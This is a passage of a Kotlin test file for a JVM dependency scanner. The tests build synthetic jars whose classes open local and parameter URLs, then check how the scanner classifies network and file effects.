                    code.invokedynamic(indy).invokestatic(mrOwner, "execute", MethodTypeDesc.ofDescriptor("(Ljava/util/function/Function;)V")).return_()
                }
            }
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in mrArt.effects)
        assertTrue(XrayGuaranteeGapCode.ISOLATED_PER_JAR_ANALYSIS in mrArt.guaranteeGapCodes)

        val openerDesc = ClassDesc.ofInternalName("com/acme/Opener")
        val localJar = tempDir.resolve("abstract-and-local.jar")
        writeJar(
            localJar,
            mapOf(
                "com/acme/Opener.class" to
                    ClassFile.of().build(openerDesc) { cb ->
                        cb.withFlags(ClassFile.ACC_PUBLIC or ClassFile.ACC_INTERFACE or ClassFile.ACC_ABSTRACT)
                        cb.withMethod("open", toUrlDesc, ClassFile.ACC_PUBLIC or ClassFile.ACC_ABSTRACT) {}
                    },
                "com/acme/LocalOpener.class" to
                    ClassFile.of().build(ClassDesc.ofInternalName("com/acme/LocalOpener")) { cb ->
                        cb.withFlags(ClassFile.ACC_PUBLIC).withInterfaceSymbols(openerDesc)
                        cb.withMethodBody("open", toUrlDesc, ClassFile.ACC_PUBLIC) { code ->
                            emitClassGetResource(code, "com/acme/LocalOpener", "a.properties")
                                .dup()
                                .invokevirtual(urlDesc, "openStream", openStreamDesc)
                                .pop()
                                .areturn()
                        }
                        cb.withMethodBody("localPath", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                            emitPathToUri(code, "/tmp").ldc(code.constantPool().stringEntry("sub/file.txt")).invokevirtual(uriDesc, "resolve", strToUriDesc)
                            code
                                .invokevirtual(uriDesc, "toURL", toUrlDesc)
                                .invokevirtual(urlDesc, "openStream", openStreamDesc)
                                .pop()
                                .return_()
                        }
                        cb.withMethodBody("localEnum", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                            code
                                .ldc(ClassDesc.ofInternalName("com/acme/LocalOpener"))
                                .invokevirtual(ClassDesc.ofInternalName("java/lang/Class"), "getClassLoader", MethodTypeDesc.ofDescriptor("()Ljava/lang/ClassLoader;"))
                            code
                                .ldc(code.constantPool().stringEntry("x.properties"))
                                .invokevirtual(ClassDesc.ofInternalName("java/lang/ClassLoader"), "getResources", MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/util/Enumeration;"))
                            code.invokeinterface(ClassDesc.ofInternalName("java/util/Enumeration"), "nextElement", MethodTypeDesc.ofDescriptor("()Ljava/lang/Object;")).checkcast(urlDesc)
                            code.invokevirtual(urlDesc, "openStream", openStreamDesc).pop().return_()
                        }
                    },
            ),
        )
        JdkRuntimeIndex.open(null).use { jdk ->
            val h = HierarchyIndex(FatJarUniverse.open(localJar), jdk)
            assertFalse(XrayUrlSinkClassifier.summarizeMethod(MethodSignature("com/acme/Opener", "open", "()Ljava/net/URL;"), h).hasDirectNetworkEvidence)
        }
        val localArt = DependencyXrayScanner.scanJar(localJar).artifacts.single()
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in localArt.effects)
        assertFalse(XrayGuaranteeGapCode.ISOLATED_PER_JAR_ANALYSIS in localArt.guaranteeGapCodes)

        val dedupJar = tempDir.resolve("condy-dedup.jar")
        writeJar(
            dedupJar,
            mapOf(
                "com/acme/CondyDedup.class" to
                    ClassFile.of().build(ClassDesc.ofInternalName("com/acme/CondyDedup")) { cb ->
                        cb.withFlags(ClassFile.ACC_PUBLIC)
                        cb.withMethodBody("both", urlParamDesc, PUB_STATIC) { code ->
                            code
                                .ldc(condyOf("s", ConstantDescs.CD_Object, openStreamMh))
                                .pop()
                                .aload(0)
                                .invokevirtual(urlDesc, "openStream", openStreamDesc)
                                .pop()
                                .return_()
                        }
                    },
            ),
        )
        val isoGap = DependencyXrayScanner.scanJar(dedupJar).guaranteeGaps.single { it.code == XrayGuaranteeGapCode.ISOLATED_PER_JAR_ANALYSIS }
        assertEquals(1, isoGap.sampleWitnesses.size, "Expected deduplicated witness: ${isoGap.sampleWitnesses}")
        assertTrue(isoGap.sampleWitnesses.none { "(condy)" in it })
    }

    @Test
    fun `covers local file url ctor and standalone classifier verdicts`() {
        val localJar = tempDir.resolve("local-file-url.jar")
        writeJar(
            localJar,
            mapOf(
                "com/acme/LocalFileUrl.class" to
                    ClassFile.of().build(ClassDesc.ofInternalName("com/acme/LocalFileUrl")) { cb ->
                        cb.withFlags(ClassFile.ACC_PUBLIC)
                        cb.withMethodBody("readLocal", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                            emitNewUrl(code, "file:///etc/hosts").invokevirtual(urlDesc, "openStream", openStreamDesc).pop().return_()
                        }
                    },
            ),
        )
        val localArt = DependencyXrayScanner.scanJar(localJar).artifacts.single()
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in localArt.effects)
        assertFalse(XrayGuaranteeGapCode.ISOLATED_PER_JAR_ANALYSIS in localArt.guaranteeGapCodes)

        val extJar = tempDir.resolve("ext-url.jar")
        writeJar(
            extJar,
            mapOf(
                "com/acme/ExtUrl.class" to
                    ClassFile.of().build(ClassDesc.ofInternalName("com/acme/ExtUrl")) { cb ->
                        cb.withFlags(ClassFile.ACC_PUBLIC)
                        cb.withMethodBody("check", urlParamDesc, PUB_STATIC) { code ->
                            code
                                .aload(0)
                                .invokevirtual(urlDesc, "openStream", openStreamDesc)
                                .pop()
                                .return_()
                        }
                    },
            ),
        )
        JdkRuntimeIndex.open(null).use { jdk ->
            val localH = HierarchyIndex(FatJarUniverse.open(localJar), jdk)
            val extH = HierarchyIndex(FatJarUniverse.open(extJar), jdk)
            val localSig = MethodSignature("com/acme/LocalFileUrl", "readLocal", "()V")
            val extSig = MethodSignature("com/acme/ExtUrl", "check", "(Ljava/net/URL;)V")
            assertEquals(
                XrayUrlSinkClassifier.UrlSinkVerdict.SUPPRESS_PROVABLY_LOCAL,
                XrayUrlSinkClassifier.filterXrayEffects(localSig, openStreamSig, rawNetAndFs, localH).verdict,
            )
            assertEquals(
                XrayUrlSinkClassifier.UrlSinkVerdict.SUPPRESS_EXTERNAL_URL_PARAM,
                XrayUrlSinkClassifier.filterXrayEffects(localSig, openStreamSig, rawNetAndFs, localH, isCondy = true).verdict,
            )
            assertEquals(
                XrayUrlSinkClassifier.UrlSinkVerdict.SUPPRESS_EXTERNAL_URL_PARAM,
                XrayUrlSinkClassifier.filterXrayEffects(extSig, openStreamSig, rawNetAndFs, extH).verdict,
            )
        }
    }

    private fun scanSingle(
        jarName: String,
        internalName: String,
        build: (ClassBuilder) -> Unit,
    ): XrayArtifactReport = scanClasses(jarName, internalName to build)

    private fun scanClasses(
        jarName: String,
        vararg classes: Pair<String, (ClassBuilder) -> Unit>,
    ): XrayArtifactReport {
        val jar = tempDir.resolve(jarName)
        val cf = ClassFile.of()
        val entries =
            classes.associate { (name, build) ->
                "$name.class" to
                    cf.build(ClassDesc.ofInternalName(name)) { cb ->
                        cb.withFlags(ClassFile.ACC_PUBLIC)
                        build(cb)
                    }
            }
        writeJar(jar, entries)
        return DependencyXrayScanner.scanJar(jar).artifacts.single()
    }

    private fun emitNewUrl(
        code: CodeBuilder,
        literal: String,
    ): CodeBuilder =
        code
        .new_(urlDesc)
        .dup()
        .ldc(code.constantPool().stringEntry(literal))
        .invokespecial(urlDesc, "<init>", strToVoidDesc)

    private fun emitClassGetResource(
        code: CodeBuilder,
        ownerInternal: String,
        resource: String,
    ): CodeBuilder =
        code
            .ldc(ClassDesc.ofInternalName(ownerInternal))
            .invokevirtual(ClassDesc.ofInternalName("java/lang/Class"), "getClassLoader", MethodTypeDesc.ofDescriptor("()Ljava/lang/ClassLoader;"))
            .ldc(code.constantPool().stringEntry(resource))
            .invokevirtual(ClassDesc.ofInternalName("java/lang/ClassLoader"), "getResource", MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/net/URL;"))

    private fun emitPathToUri(
        code: CodeBuilder,
        path: String,
    ): CodeBuilder {
        val pathDesc = ClassDesc.ofInternalName("java/nio/file/Path")
        return code
            .ldc(code.constantPool().stringEntry(path))
            .iconst_0()
            .anewarray(ConstantDescs.CD_String)
            .invokestatic(pathDesc, "of", MethodTypeDesc.ofDescriptor("(Ljava/lang/String;[Ljava/lang/String;)Ljava/nio/file/Path;"), true)
            .invokeinterface(pathDesc, "toUri", MethodTypeDesc.ofDescriptor("()Ljava/net/URI;"))
    }

    private fun condyOf(
        name: String,
        type: ClassDesc,
        arg: ConstantDesc,
    ): DynamicConstantDesc<Any> = DynamicConstantDesc.ofNamed(condyInvokeBsm, name, type, arg)

    private fun writeJar(
        dest: Path,
        entries: Map<String, ByteArray>,
    ) {
        val out = ByteArrayOutputStream()
        ZipOutputStream(out).use { zos ->
            for ((name, data) in entries.toSortedMap()) {
                zos.putNextEntry(ZipEntry(name))
                zos.write(data)
                zos.closeEntry()
            }
        }
        Files.write(dest, out.toByteArray())
    }

    companion object {
        private const val PUB_STATIC = ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC
        private val urlDesc = ClassDesc.ofInternalName("java/net/URL")
        private val uriDesc = ClassDesc.ofInternalName("java/net/URI")
        private val sysDesc = ClassDesc.ofInternalName("java/lang/System")
        private val httpConnDesc = ClassDesc.ofInternalName("java/net/HttpURLConnection")
        private val httpsConnDesc = ClassDesc.ofInternalName("javax/net/ssl/HttpsURLConnection")
        private val openConnDesc = MethodTypeDesc.ofDescriptor("()Ljava/net/URLConnection;")
        private val openStreamDesc = MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;")
        private val respCodeDesc = MethodTypeDesc.ofDescriptor("()I")
        private val urlParamDesc = MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V")
        private val urlObjParamDesc = MethodTypeDesc.ofDescriptor("(Ljava/net/URL;Ljava/lang/Object;)V")
        private val strToVoidDesc = MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)V")
        private val strToStrDesc = MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/lang/String;")
        private val strToUriDesc = MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/net/URI;")
        private val toUrlDesc = MethodTypeDesc.ofDescriptor("()Ljava/net/URL;")
        private val mainDesc = MethodTypeDesc.ofDescriptor("([Ljava/lang/String;)V")
        private val openStreamSig = MethodSignature("java/net/URL", "openStream", "()Ljava/io/InputStream;")
        private val rawNetAndFs = setOf(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP, JvmEffect.JVM_EFFECT_FS_READ)
        private val openStreamMh = MethodHandleDesc.ofMethod(DirectMethodHandleDesc.Kind.VIRTUAL, urlDesc, "openStream", openStreamDesc)
        private val condyInvokeBsm =
            MethodHandleDesc.ofMethod(
                DirectMethodHandleDesc.Kind.STATIC,
                ClassDesc.ofInternalName("java/lang/invoke/ConstantBootstraps"),
                "invoke",
                MethodTypeDesc.ofDescriptor("(Ljava/lang/invoke/MethodHandles\$Lookup;Ljava/lang/String;Ljava/lang/Class;Ljava/lang/invoke/MethodHandle;[Ljava/lang/Object;)Ljava/lang/Object;"),
            )
        private val emptyUniverse =
            object : ClasspathUniverse {
                override val runtimeKind = RuntimeKind.HOTSPOT_AOT
                override val packagingLayout = PackagingLayout.FAT_JAR
                override val jarName = "empty.jar"
                override val mainAttributes = emptyMap<String, String>()
                override val allClassNames = emptySet<String>()
                override val appClassNames = emptySet<String>()
                override val libraryClassNames = emptySet<String>()
                override val loaderClassNames = emptySet<String>()
                override val nativeLibraryEntries = emptyList<ClasspathUniverse.NativeLibraryEntry>()
                override val canonicalContentSha256 = "0".repeat(64)
                override val unsealedArchiveSha256 = "0".repeat(64)
                override val isSignedOuterJar = false

                override fun findClassBytes(internalName: String): ByteArray? = null

                override fun readResource(path: String): ByteArray? = null

                override fun readAllResources(path: String): List<ByteArray> = emptyList()

                override fun listResources(prefix: String): List<String> = emptyList()

                override fun validateHygiene() {}
            }
    }
}
